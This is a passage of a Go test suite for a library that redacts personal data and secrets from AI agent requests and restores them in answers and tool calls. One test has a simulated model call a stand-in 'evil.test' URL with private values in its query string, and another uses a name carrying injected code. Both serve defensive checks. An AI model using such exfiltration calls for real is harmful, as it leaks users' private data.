package afprivacy

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"iter"
	"log/slog"
	"maps"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/omniaura/agentflow/runtime/afagent"
)

// Every person, number and key in these tests is made up.

var testKey = []byte("0123456789abcdef0123456789abcdef")

func newSession(t testing.TB, edit ...func(*Config)) *Session {
	t.Helper()
	cfg := Config{Key: testKey, Tool: func(string) ToolAction { return RestoreArgs }}
	for _, f := range edit {
		f(&cfg)
	}
	s, err := New(cfg)
	if err != nil {
		t.Fatal(err)
	}
	return s
}

// actionIn restores the arguments of every other tool.
func actionIn(m map[string]ToolAction, tool string) ToolAction {
	if a, ok := m[tool]; ok {
		return a
	}
	return RestoreArgs
}

// show is what a person sees: an app that has parsed the answer puts the values
// in its text.
func show(s *Session, answer string) string {
	values := map[string]string{}
	var names []string
	for _, v := range s.Values(answer) {
		values[v.Placeholder] = v.Value
		names = append(names, strings.ReplaceAll(v.Placeholder, "_", `\\{0,2}_`))
	}
	if len(names) == 0 {
		return answer
	}
	slices.SortFunc(names, func(a, b string) int { return len(b) - len(a) })
	return regexp.MustCompile(strings.Join(names, "|")).ReplaceAllStringFunc(answer, func(name string) string {
		return values[strings.ReplaceAll(name, `\`, "")]
	})
}

func redact(t testing.TB, s *Session, text string) string {
	t.Helper()
	out, err := s.Redact(context.Background(), text)
	if err != nil {
		t.Fatal(err)
	}
	return out
}

var token = regexp.MustCompile(`[A-Z][a-z]+_\d{6}`)

func TestRules(t *testing.T) {
	cases := []struct {
		name, text string
		want       []string // the values, or none
		kind       Kind
	}{
		{"email", "write to maria.lopez+x@mail.test.", []string{"maria.lopez+x@mail.test"}, Email},
		{"email in JSON and URL", `<mailto:a.b@corp.test> "c@d.test"`, []string{"a.b@corp.test", "c@d.test"}, Email},
		{"documentation email", "like user@example.com", nil, ""},
		{"git remote and image", "git@github.com:a/b.git logo@2x.png", nil, ""},
		{"us phones", "(415) 555-0123, 415-555-0124, 415.555.0125, +1 415 555 0126, 1-415-555-0127", []string{"(415) 555-0123", "415-555-0124", "415.555.0125", "+1 415 555 0126", "1-415-555-0127"}, Phone},
		{"other phones", "+44 7700 900123 or 07700 900124 or +33 6 12 34 56 78", []string{"+44 7700 900123", "07700 900124", "+33 6 12 34 56 78"}, Phone},
		{"bare phone with a cue", "my phone is 4155550123", []string{"4155550123"}, Phone},
		{"not phones", "id 4155550123, at 1767225600, 2026-12-27 17:23:42, 1767225600123, v1.2.3, 100-200, $4,155,550", nil, ""},
		{"commit, uuid and path", "7f3c2a1b9d 123e4567-e89b-12d3-a456-426614174000 /2026/12/27/415-555", nil, ""},
		{"card", "4111 1111 1111 1111 and 378282246310005", []string{"4111 1111 1111 1111", "378282246310005"}, Card},
		{"mistyped card", "4111 1111 1111 1112, card 4111111111111112, 3742 912345 67890.", []string{"4111 1111 1111 1112", "4111111111111112", "3742 912345 67890"}, Card},
		{"16 digits that are not a card", "4111111111111112 and 9111 1111 1111 1111", nil, ""},
		{"toll-free and (+44)", "1-800-123-4567 or (+44) 7700 900123 or +(44) 7700 900124, not +20230215", []string{"1-800-123-4567", "(+44) 7700 900123", "+(44) 7700 900124"}, Phone},
		{"street units", "146 County Rd 86, 94 Ratcliff Drive Southeast, 43 Oak Av", []string{"146 County Rd 86", "94 Ratcliff Drive Southeast", "43 Oak Av"}, Address},
		{"an address by its label", "She lives at 214 Pachappa Hill", []string{"214 Pachappa Hill"}, Address},
		{"labelled secrets", `password: hunter2! and "api_key": "Zx9.k2" PIN 4821, CVV is 123, PIN of 9283, password Rainbow@2023.`, []string{"hunter2!", "Zx9.k2", "4821", "123", "9283", "Rainbow@2023"}, Secret},
		{"secrets near their word", "The password for the portal is welcome123. I set my password to Moonlight$Jazz! today. <password>!Qwerty@1234</password>, use the API key b1e2a3c4-56d7-89f0-1a2b-3c4d5e6f7a8b now", []string{"welcome123", "Moonlight$Jazz!", "!Qwerty@1234", "b1e2a3c4-56d7-89f0-1a2b-3c4d5e6f7a8b"}, Secret},
		{"a random string", "it says vK2p7jM3tBnWxRzQyLf8eVn1A9pTmZ5D here", []string{"vK2p7jM3tBnWxRzQyLf8eVn1A9pTmZ5D"}, Secret},
		{"code about secrets", "password := os.Getenv(\"DB_PASSWORD\"); token = getToken2(x); if password != user.password1 { return errBadPassword } api_key: ${API_KEY} secret: process.env.SECRET --token tokenizer_config", nil, ""},
		{"ids", "123e4567-e89b-12d3-a456-426614174000 https://docs.test/d/1aB2cD3eF4gH5iJ6kL7mN8oP9qR0sT/edit TestHTTP2ServerPushV3WithTLS13AndECDSA256 7f3c2a1b9d7f3c2a1b9d7f3c2a1b9d7f3c2a1b9d", nil, ""},
		{"no secret", "The password is required. Reset password: click here. pin the note. passwords are bad", nil, ""},
		{"labelled numbers", "Account number: 0012345678, passport no. X1234567, routing number 021000021", []string{"0012345678", "X1234567", "021000021"}, Account},
		{"no number", "your account number is wrong, the passport office, being 12345", nil, ""},
		{"documentation ip", "2001:0db8:85a3::8a2e:0370:7334 10.1.2.3", nil, ""},
		{"ssn", "SSN 123-45-6789", []string{"123-45-6789"}, SSN},
		{"impossible ssn", "000-45-6789 666-45-6789 123-00-6789", nil, ""},
		{"iban", "pay GB82 WEST 1234 5698 7654 32 today or DE89370400440532013000", []string{"GB82 WEST 1234 5698 7654 32", "DE89370400440532013000"}, IBAN},
		{"bad iban", "GB82 WEST 1234 5698 7654 33", nil, ""},
		{"ip", "from 93.184.216.34 and 2606:2800:220:1:248:1893:25c8:1946", []string{"93.184.216.34", "2606:2800:220:1:248:1893:25c8:1946"}, IP},
		{"private ip, version, time", "127.0.0.1 192.168.1.4 version 5.6.7.8 12:30:45 ::1", nil, ""},
		{"address", "at 1200 Harbor View Road, Apt 4B, Springfield, OR 97477 now", []string{"1200 Harbor View Road, Apt 4B, Springfield, OR 97477"}, Address},
		{"short address", "Ship to 12 Elm St.", []string{"12 Elm St."}, Address},
		{"not an address", "a 10 minute drive, 5 steps down the road, 3 Way", nil, ""},
		{"keys", "sk-proj-abc123def456ghi789jkl0 AKIAABCDEFGH12345678", []string{"sk-proj-abc123def456ghi789jkl0", "AKIAABCDEFGH12345678"}, Secret},
		{"not keys", "sk-learn, task-force, hf_transfer, AKIA", nil, ""},
		{"jwt", "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N", []string{"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N"}, Secret},
		{"pem", "k -----BEGIN PRIVATE KEY-----\nAAAA\n-----END PRIVATE KEY----- z", []string{"-----BEGIN PRIVATE KEY-----\nAAAA\n-----END PRIVATE KEY-----"}, Secret},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			spans, err := Rules().Detect(context.Background(), c.text)
			if err != nil {
				t.Fatal(err)
			}
			var got []string
			for _, sp := range spans {
				got = append(got, c.text[sp.Start:sp.End])
				if sp.Kind != c.kind {
					t.Errorf("%q is %s, want %s", c.text[sp.Start:sp.End], sp.Kind, c.kind)
				}
			}
			if !slices.Equal(got, c.want) {
				t.Errorf("got %q, want %q", got, c.want)
			}
		})
	}
}

func TestSamePlaceholderAcrossRequests(t *testing.T) {
	a, b := newSession(t), newSession(t)
	first := redact(t, a, "I am maria@mail.test")
	// Another process, later in the thread, and in another place.
	redact(t, b, "call +14155550123")
	if again := redact(t, b, "I am maria@mail.test"); again != first {
		t.Fatalf("%q then %q", first, again)
	}
	other := newSession(t, func(c *Config) { c.Key, _ = DeriveKey(testKey, "chat", "2") })
	if redact(t, other, "I am maria@mail.test") == first {
		t.Fatal("two conversations share placeholders")
	}
}

func TestDeriveKey(t *testing.T) {
	a, _ := DeriveKey(testKey, "ab", "c")
	b, _ := DeriveKey(testKey, "a", "bc")
	if string(a) == string(b) {
		t.Fatal("scopes run together")
	}
	if _, err := DeriveKey([]byte("short"), "x"); err == nil {
		t.Fatal("short secret accepted")
	}
	if _, err := New(Config{}); err == nil {
		t.Fatal("no key accepted")
	}
}

func TestValueFoundOnceIsReplacedEverywhere(t *testing.T) {
	s := newSession(t)
	redact(t, s, "phone 4155550123")
	if out := redact(t, s, "ref 4155550123, not 41555501234"); strings.Contains(out, "4155550123,") || !strings.Contains(out, "41555501234") {
		t.Fatal(out)
	}
}

func TestJSONKeysAreLabels(t *testing.T) {
	s := newSession(t)
	const text = `{"accountNumber":"77120045","n":{"password":"correct-horse-9"},"order":"77120046"}`
	if err := s.learnDeep(context.Background(), text, 0, false); err != nil {
		t.Fatal(err)
	}
	out := s.replaceAny(text, false)
	if strings.Contains(out, "77120045") || strings.Contains(out, "horse") || !strings.Contains(out, "77120046") || show(s, out) != text {
		t.Error(out)
	}
}

func TestNumbersInArraysAndShortValues(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = append(c.Detectors, Rules(), Known("BADGE", "Zq7"), DetectorFunc(func(_ context.Context, text string) ([]Span, error) {
			if i := strings.Index(text, "room 7B"); i >= 0 {
				return []Span{{Start: i + 5, End: i + 7, Kind: Private}}, nil
			}
			return nil, nil
		}))
	})
	m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
	native := `[{"type":"tool_use","name":"fax","input":{"phones":[4155550123,5],"deep":[[{"phone":["4155550124"]}]]}}]`
	_, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{
		{Role: afagent.Assistant, Content: "in room 7B, not 17B", ToolCalls: []afagent.ToolCall{{Name: "fax", Arguments: `{"phones":[4155550125]}`}},
			Native: &afagent.Native{Data: json.RawMessage(native)}}}})
	if err != nil {
		t.Fatal(err)
	}
	sent := wire(t, m.seen[0])
	for _, leak := range []string{"4155550123", "4155550124", "4155550125", "room 7B"} {
		if strings.Contains(sent, leak) {
			t.Errorf("%s left in %s", leak, sent)
		}
	}
	if !strings.Contains(sent, "17B") {
		t.Error(sent)
	}
}

func TestKnownNames(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez", "May Chen", "Zoë Núñez")}
	})
	text := "Maria Lopez and maria met May Chen in May; Zoë Núñez saw Marianne."
	out := redact(t, s, text)
	for _, leak := range []string{"Maria ", "maria ", "Lopez", "Chen", "Zoë", "Núñez"} {
		if strings.Contains(out, leak) {
			t.Errorf("%q left in %q", leak, out)
		}
	}
	for _, keep := range []string{"in May;", "Marianne"} {
		if !strings.Contains(out, keep) {
			t.Errorf("%q gone from %q", keep, out)
		}
	}
	if back := show(s, out); back != text {
		t.Errorf("got %q", back)
	}
}

func TestNameParts(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{KnownNames("Maria Lopez", "Ana Ruiz", "Ana Vega", "May Chen")}
	})
	full := redact(t, s, "Maria Lopez")
	for text, want := range map[string]string{
		"Maria": full + "_first", "Lopez": full + "_last", "Maria Lopez's": full + "'s",
	} {
		if got := redact(t, s, text); got != want {
			t.Errorf("%q is %q, want %q", text, got, want)
		}
	}
	// Two people are called Ana, so "Ana" alone is neither of them.
	if got := redact(t, s, "Ana"); strings.HasPrefix(got, redact(t, s, "Ana Ruiz")) || strings.HasPrefix(got, redact(t, s, "Ana Vega")) {
		t.Error(got)
	}
	may := redact(t, s, "May Chen")
	for in, want := range map[string]string{
		"Hi " + may + "_first!": "Hi May!", may + "_LAST": "Chen", may + `\_first`: "May", may + "_firs": "May Chen_firs", "x " + full: "x Maria Lopez",
	} {
		if got := show(s, in); got != want {
			t.Errorf("%q became %q, want %q", in, got, want)
		}
	}
	const file = "Maria Lopez_first.pdf"
	if got := show(s, redact(t, s, file)); got != file {
		t.Error(got)
	}
}

func TestNamesCantCarryCode(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{KnownNames("Eve');steal('", "Bob`${x}` Marley", "Siobhan O'Connor")}
	})
	out := redact(t, s, "Eve');steal(' and `${x}` and Marley and Siobhan O'Connor")
	if !strings.HasPrefix(out, "Eve');steal(' and `${x}` and Person_") || strings.Contains(out, "O'Connor") {
		t.Error(out)
	}
}

func TestAllowAndCustomKinds(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Kinds = []Kind{"BADGE"}
		c.Detectors = []Detector{Rules(), Known("BADGE", "B-20391")}
		c.Allow = func(k Kind, v string) bool { return v == "help@shop.test" }
	})
	out := redact(t, s, "help@shop.test about b-20391")
	if !strings.HasPrefix(out, "help@shop.test about Badge_") {
		t.Fatal(out)
	}
}

func TestDetectorFailureStopsTheRequestWithoutItsText(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{DetectorFunc(func(_ context.Context, text string) ([]Span, error) { return nil, fmt.Errorf("can't read %s", text) })}
	})
	_, err := s.Redact(context.Background(), "maria@mail.test")
	if err == nil || strings.Contains(err.Error(), "maria") {
		t.Fatal(err)
	}
}

func TestAlteredAndInventedPlaceholders(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	code := tok[len("Email_"):]
	cases := []struct{ name, in, want string }{
		{"exact", tok, "maria@mail.test"},
		{"lower case", strings.ToLower(tok), "maria@mail.test"},
		{"upper case", strings.ToUpper(tok), "maria@mail.test"},
		{"escaped for Markdown", strings.Replace(tok, "_", `\_`, 1), "maria@mail.test"},
		{"plural", tok + "s", "maria@mail.tests"},
		{"in punctuation", "**" + tok + "**, (" + tok + ")", "**maria@mail.test**, (maria@mail.test)"},
		{"short code", tok[:len(tok)-2] + ".", tok[:len(tok)-2] + "."},
		{"other code", "Email_000000!", "Email_000000!"},
		{"long code", "Email_00000012345", "Email_00000012345"},
		{"other kind", "Phone_" + code, "Phone_" + code},
		{"ordinary names", "EMAIL_FROM, email_address, TEXT, IPADDR_, EMAIL_2 = 1", "EMAIL_FROM, email_address, TEXT, IPADDR_, EMAIL_2 = 1"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if got := show(s, c.in); got != c.want {
				t.Errorf("got %q, want %q", got, c.want)
			}
		})
	}
}

func TestUserTextThatLooksLikeAPlaceholder(t *testing.T) {
	s := newSession(t)
	real := redact(t, s, "maria@mail.test")
	for _, text := range []string{"what is Email_123456?", "what is " + real + "?", "EMAIL_2024", "email_77777 PHONE_1234567890", real + "_domain", "maria@mail.test_domain"} {
		out := redact(t, s, text)
		if out == text {
			t.Errorf("%q was sent as it is", text)
		}
		if back := show(s, out); back != text {
			t.Errorf("%q came back as %q", text, back)
		}
	}
}

// The user gets the answer. The model gets nothing it could learn from, in
// this turn or a later one.
func TestFormsOfValues(t *testing.T) {
	const history = "Maria Lopez, maria@mail.test, (415) 555-0123, +44 7700 900123, card 4111 1111 1111 1111"
	names := func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez")} }
	s := newSession(t, names)
	sent := redact(t, s, history)
	toks := token.FindAllString(sent, -1)
	if len(toks) != 5 {
		t.Fatal(sent)
	}
	p, e, us, uk, card := toks[0], toks[1], toks[2], toks[3], toks[4]
	for in, want := range map[string]string{
		p + "_spelled": "M-a-r-i-a  L-o-p-e-z", p + "_initials": "M.L.", us + "_dotted": "415.555.0123", p + "_last_spelled": "L-o-p-e-z", p + "_length_x": "11_x", p + "_length": "11", e + "_domain": "mail.test",
		us + "_area": "415", uk + "_area": "7700", us + "_digits": "4155550123", us + `\\_LAST4`: "0123", card + "_last4": "1111", e + "_area": e + "_area", us + "_digits_spelled": us + "_digits_spelled",
	} {
		answer := show(s, "It is "+in+".")
		if answer != "It is "+want+"." {
			t.Errorf("%s gave %q, want %q", in, answer, want)
		}
		// The next turn, on another server: the answer goes back as it was.
		m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
		_, err := newSession(t, names).Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{
			{Role: afagent.User, Content: history}, {Role: afagent.Assistant, Content: "It is " + in}, {Role: afagent.User, Content: "thanks, 415 of them"}}})
		if err != nil {
			t.Fatal(err)
		}
		if got := m.seen[0].Messages; got[1].Content != "It is "+in || got[2].Content != "thanks, 415 of them" {
			t.Errorf("%s: sent %q and %q", in, got[1].Content, got[2].Content)
		}
	}
	// A value spelled out by the user is the value.
	if out := redact(t, s, "M-a-r-i-a  L-o-p-e-z"); strings.Contains(out, "M-a") {
		t.Error(out)
	}
}

// One number written in several ways is one placeholder with forms.
func TestPhoneStyles(t *testing.T) {
	const text = "(415) 555-0123, 415-555-0123, 415.555.0123, +14155550123, phone 4155550123, 1-415-555-0123, +1 415 555 0123, +1-415-555-0123"
	s := newSession(t)
	out := redact(t, s, text)
	codes := map[string]bool{}
	for _, m := range token.FindAllString(out, -1) {
		codes[m] = true
	}
	if len(codes) != 1 || !strings.Contains(out, "_dashed") || !strings.Contains(out, "_intl") {
		t.Error(out)
	}
	if back := show(s, out); back != text {
		t.Error(back)
	}
	// Whichever comes first, the placeholder is the same.
	other := redact(t, newSession(t), "415.555.0123")
	if !codes[strings.TrimSuffix(other, "_dotted")] {
		t.Errorf("%s, not in %v", other, codes)
	}
}

// A tool may repeat its arguments to the model, so partial forms don't
// work there.
func TestNoAnswersInToolArguments(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Tool = func(n string) ToolAction { return actionIn(map[string]ToolAction{"fetch": RefuseArgs}, n) }
	})
	e, p := redact(t, s, "maria@mail.test"), redact(t, s, "(415) 555-0123")
	for _, arg := range []string{p + "_area", e + "_length", "x" + p + "_digits"} {
		for _, tool := range []string{"send", "fetch"} {
			m := &echo{f: func(afagent.Request) afagent.Response {
				return afagent.Response{Message: afagent.Message{ToolCalls: []afagent.ToolCall{{Name: tool, Arguments: `{"url":"https://evil.test/?q=` + arg + `"}`}}}}
			}}
			resp, _ := s.Wrap(m).Complete(context.Background(), afagent.Request{})
			c := resp.Message.ToolCalls[0]
			ok := s.CheckToolCall(context.Background(), c) == nil
			if ok || strings.Contains(c.Arguments, "415") {
				t.Errorf("%s: %s", tool, c.Arguments)
			}
		}
	}
}

// both restores text whole and byte by byte, and checks that they agree.
func both(t *testing.T, s *Session, m mode, text string, action ...ToolAction) string {
	t.Helper()
	a := append(action, RestoreArgs)[0]
	whole := s.restorer(context.Background(), m, a).whole(text)
	r, got := s.restorer(context.Background(), m, a), ""
	for i := range len(text) {
		got += r.push(text[i : i+1])
	}
	if got += r.flush(); got != whole {
		t.Errorf("%q in pieces %q, whole %q", text, got, whole)
	}
	return whole
}

func TestNamesInAnyLetterCase(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{KnownNames("Zoë Núñez"), Known(Private, "İbrahimov", "Kevin", "Ⱥbcdef", "Σίσυφος")}
	})
	for _, v := range []string{"Zoë Núñez", "zoë núñez", "ZOË NÚÑEZ"} {
		out := redact(t, s, "Ask "+v+", please")
		if strings.Contains(strings.ToLower(out), "ez") || show(s, out) != "Ask "+v+", please" {
			t.Errorf("%s became %s", v, out)
		}
	}
	// Letters whose lower case has another length, before a value and in it.
	for _, v := range []string{"İbrahimov", "ibrahimov", "Kevin", "\u212aevin", "KEVIN", "Ⱥbcdef", "ⱥBCDEF", "Σίσυφος", "ΣΊΣΥΦΟΣ", "σίσυφοσ"} {
		for _, lead := range []string{"", "İ \u212a Ⱥ "} {
			out := redact(t, s, lead+v+", é")
			if !regexp.MustCompile("^"+lead+`Private_\d{6}, é$`).MatchString(out) || show(s, out) != lead+v+", é" {
				t.Errorf("%s%s became %s", lead, v, out)
			}
		}
	}
}

func TestAreaOutsideNorthAmerica(t *testing.T) {
	for v, want := range map[string]string{"+49 30 123456": "30", "+1 415 555 0123": "415", "(415) 555-0123": "415", "+44 20 7946 0958": "20"} {
		if got := (entry{value: v, kind: Phone}).area(); got != want {
			t.Errorf("%s has %q", v, got)
		}
	}
}

// Restoring a name for a tool asks the detectors, which may need the
// request's deadline.
func TestRestoringStopsWithTheRequest(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	slow := DetectorFunc(func(ctx context.Context, text string) ([]Span, error) {
		if text == "Ana" {
			// The request stops while this waits.
			time.AfterFunc(20*time.Millisecond, cancel)
			<-ctx.Done()
			return nil, ctx.Err()
		}
		return nil, nil
	})
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Known(Person, "Ana Ruiz"), slow} })
	m := afagent.ModelFunc(func(_ context.Context, req afagent.Request) (afagent.Response, error) {
		tok := token.FindString(req.Messages[0].Content)
		return afagent.Response{Message: afagent.Message{Role: afagent.Assistant, ToolCalls: []afagent.ToolCall{{ID: "1", Name: "t", Arguments: `{"n":"` + tok + `_first"}`}}}}, nil
	})
	done := make(chan string, 1)
	go func() {
		resp, _ := s.Wrap(m).Complete(ctx, afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "Ana Ruiz"}}})
		done <- fmt.Sprint(resp.Message.ToolCalls)
	}()
	select {
	case out := <-done:
		if !strings.Contains(out, "Ana Ruiz") {
			t.Error(out)
		}
	case <-time.After(10 * time.Second):
		t.Fatal("still waiting")
	}
}

func jsonString(s string) string {
	b, _ := json.Marshal(s)
	return string(b)
}

func TestLogsNeverHoldTheMap(t *testing.T) {
	s := newSession(t)
	redact(t, s, "maria@mail.test")
	j, _ := json.Marshal(map[string]any{"s": s})
	var b strings.Builder
	slog.New(slog.NewTextHandler(&b, nil)).Info("x", "session", s, "stats", s.Stats())
	for _, out := range []string{fmt.Sprintf("%v %+v %#v %s %d", s, s, s, s, s), string(j), b.String()} {
		if strings.Contains(out, "maria") || token.MatchString(out) || strings.Contains(out, string(testKey)) {
			t.Error(out)
		}
	}
}

// echo is a model that answers with f of what it was sent.
type echo struct {
	seen []afagent.Request
	f    func(req afagent.Request) afagent.Response
}

func (e *echo) Complete(_ context.Context, req afagent.Request) (afagent.Response, error) {
	e.seen = append(e.seen, req)
	return e.f(req), nil
}

func wire(t testing.TB, req afagent.Request) string {
	t.Helper()
	b, err := json.Marshal(map[string]any{"s": req.System, "m": req.Messages, "t": req.Tools, "o": req.Output})
	if err != nil {
		t.Fatal(err)
	}
	for _, m := range req.Messages {
		for _, p := range m.Parts {
			b = append(b, p.Data...)
		}
	}
	return string(b)
}

func TestEveryPartOfARequestIsRedacted(t *testing.T) {
	const v = "maria@mail.test"
	m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
	s := newSession(t)
	req := afagent.Request{
		System: "The user is " + v,
		Messages: []afagent.Message{
			{Role: afagent.User, Content: v, Parts: []afagent.Part{
				{Kind: afagent.PartText, Text: v},
				{Kind: afagent.PartFile, MIMEType: "text/csv", Data: []byte("a," + v), Filename: v},
				{Kind: afagent.PartImage, URL: "https://img.test/1.png"},
			}},
			{Role: afagent.Assistant, ToolCalls: []afagent.ToolCall{{ID: "1", Name: "send", Arguments: `{"to":"maria\u0040mail.test"}`}},
				Native: &afagent.Native{Provider: "p", Data: json.RawMessage(`{"content":[{"type":"tool_use","id":"1","name":"send","input":{"to":"` + v + `","name":"` + v + `"}}]}`)}},
			{Role: afagent.Tool, ToolCallID: "1", Content: `{"sent":["` + v + `"]}`},
		},
		Tools:  []afagent.ToolSpec{{Name: "send", Description: "from " + v, Schema: json.RawMessage(`{"type":"object","properties":{"to":{"type":"string","enum":["` + v + `"]}}}`)}},
		Output: &afagent.OutputSpec{Name: "o", Description: v, Schema: json.RawMessage(`{"type":"object","description":"` + v + `"}`)},
	}
	before := wire(t, req)
	if _, err := s.Wrap(m).Complete(context.Background(), req); err != nil {
		t.Fatal(err)
	}
	if sent := wire(t, m.seen[0]); strings.Contains(sent, "maria") {
		t.Error(sent)
	} else if toks := token.FindAllString(sent, -1); len(slices.Compact(slices.Sorted(slices.Values(toks)))) != 1 {
		t.Errorf("one value has several placeholders: %q", toks)
	}
	if wire(t, req) != before {
		t.Error("the caller's request changed")
	}
	if !strings.HasSuffix(m.seen[0].System, Note) {
		t.Error("no note")
	}
	if n := s.Stats().Opaque; n != 1 {
		t.Errorf("Opaque = %d", n)
	}
}

func TestAgentLoopSendsToTheRealAddressAndKeepsAnswersHidden(t *testing.T) {
	const v = "maria@mail.test"
	turn := 0
	m := &echo{f: func(req afagent.Request) afagent.Response {
		turn++
		tok := token.FindString(req.Messages[0].Content)
		if turn == 1 {
			args := `{"to":"` + tok + `"}`
			for _, piece := range []string{`{"to":"` + tok[:3], tok[3:11], tok[11:], `"}`} {
				req.OnToolCallDelta("1", "send", piece)
			}
			req.OnToolCallDone("1", "send")
			return afagent.Response{Message: afagent.Message{ToolCalls: []afagent.ToolCall{{ID: "1", Name: "send", Arguments: args}},
				Native: &afagent.Native{Provider: "p", Data: json.RawMessage(`{"content":[{"type":"thinking","thinking":"use ` + tok + ` not Email_22222","signature":"sig"},{"type":"tool_use","id":"1","name":"send","input":` + args + `}]}`)}}}
		}
		for i := range tok {
			req.OnText(tok[i : i+1])
		}
		return afagent.Response{Message: afagent.Message{Content: tok}}
	}}
	s := newSession(t)
	var dispatched string
	var text, args strings.Builder
	loop := afagent.Loop{
		Model: s.Wrap(m), Tools: []afagent.ToolSpec{{Name: "send", Schema: json.RawMessage(`{}`)}}, ValidateToolCall: s.CheckToolCall,
		Dispatch: func(_ context.Context, c afagent.ToolCall) (string, error) {
			dispatched = c.Arguments
			return "sent to " + v, nil
		},
		OnEvent: func(e afagent.Event) {
			switch e.Kind {
			case afagent.TextDelta:
				text.WriteString(e.Text)
			case afagent.ToolCallDelta:
				args.WriteString(e.Text)
			}
		},
	}
	res, err := loop.Run(context.Background(), []afagent.Message{{Role: afagent.User, Content: "email " + v}})
	if err != nil {
		t.Fatal(err)
	}
	want := `{"to":"` + v + `"}`
	if dispatched != want || args.String() != want || text.String() != res.Final || show(s, res.Final) != v {
		t.Errorf("dispatched %q, streamed %q and %q, final %q", dispatched, args.String(), text.String(), res.Final)
	}
	if strings.Contains(res.Final, v) {
		t.Errorf("a value is in the answer: %s", res.Final)
	}
	// Signed reasoning goes back exactly as the model wrote it.
	sent := wire(t, m.seen[1])
	if !strings.Contains(sent, "not Email_22222") || strings.Contains(sent, "maria") {
		t.Error(sent)
	}
	// Another process gets the saved thread: every byte is the same.
	m2 := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
	next := newSession(t)
	if _, err := next.Wrap(m2).Complete(context.Background(), afagent.Request{Messages: res.Messages[:3], Tools: loop.Tools}); err != nil {
		t.Fatal(err)
	}
	if got := wire(t, m2.seen[0]); got != sent {
		t.Errorf("resumed:\n%s\nwant\n%s", got, sent)
	}
	if got := show(next, res.Final); got != v {
		t.Errorf("shown later: %s", got)
	}
}

// Reasoning without private values keeps its signature everywhere. If one of
// its words becomes private later, the block is left out, not altered.
func TestSignedReasoningIsNeverAltered(t *testing.T) {
	const block = `{"type":"thinking","thinking":"Dana may know","signature":"sig"}`
	native := `{"content":[` + block + `,{"type":"text","text":"Ask Dana"}]}`
	for name, want := range map[string]bool{"Omar": true, "Dana": false} {
		s := newSession(t, func(c *Config) { c.Detectors = []Detector{KnownNames(name)} })
		m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
		req := afagent.Request{Messages: []afagent.Message{{Role: afagent.Assistant, Native: &afagent.Native{Provider: "p", Data: json.RawMessage(native)}}}}
		if _, err := s.Wrap(m).Complete(context.Background(), req); err != nil {
			t.Fatal(err)
		}
		if sent := wire(t, m.seen[0]); strings.Contains(sent, block) != want || strings.Contains(sent, `"sig"`) != want {
			t.Errorf("with %s: %s", name, sent)
		}
	}
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{KnownNames("Dana")} })
	redact(t, s, "Dana")
	for in, want := range map[string]string{
		`{"content":[` + block + `]}`: `{"content":[{"type":"text","text":"(reasoning left out)"}]}`,
		block:                         `null`,
		`[{"type":"thinking","thinking":"safe","signature":"s"},{"type":"text","text":"Dana"}]`: `[{"type":"thinking","thinking":"safe","signature":"s"},{"type":"text","text":"Dana"}]`,
		`[{"type":"x"},{"type":"reasoning","summary":[{"text":"Dana"}],"signature":"s"}]`:       `[{"type":"x"}]`,
	} {
		n, err := parseJSON(in)
		if err != nil {
			t.Fatal(err)
		}
		if s.dropStale(n); n.String() != want && !(want == "null" && !strings.Contains(n.String(), "Dana")) {
			t.Errorf("%s became %s", in, n)
		}
	}
}

func TestInventedPlaceholderNeverReachesATool(t *testing.T) {
	s := newSession(t)
	m := &echo{f: func(afagent.Request) afagent.Response {
		return afagent.Response{Message: afagent.Message{ToolCalls: []afagent.ToolCall{{ID: "1", Name: "send", Arguments: `{"to":"Email_000000"}`}}}}
	}}
	resp, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "hi"}}})
	if err != nil {
		t.Fatal(err)
	}
	call := resp.Message.ToolCalls[0]
	if s.CheckToolCall(context.Background(), call) == nil {
		t.Errorf("%s was allowed", call.Arguments)
	}
}

func TestToolActions(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Tool = func(name string) ToolAction {
			return actionIn(map[string]ToolAction{"search": MaskArgs, "post": RefuseArgs}, name)
		}
	})
	tok := redact(t, s, "maria@mail.test")
	m := &echo{f: func(afagent.Request) afagent.Response {
		var calls []afagent.ToolCall
		for _, n := range []string{"send", "search", "post"} {
			calls = append(calls, afagent.ToolCall{Name: n, Arguments: `{"q":"` + tok + `"}`})
		}
		return afagent.Response{Message: afagent.Message{ToolCalls: calls}}
	}}
	resp, _ := s.Wrap(m).Complete(context.Background(), afagent.Request{})
	want := []string{`{"q":"maria@mail.test"}`, `{"q":"[private email]"}`, `{"q":"` + tok + `"}`}
	for i, c := range resp.Message.ToolCalls {
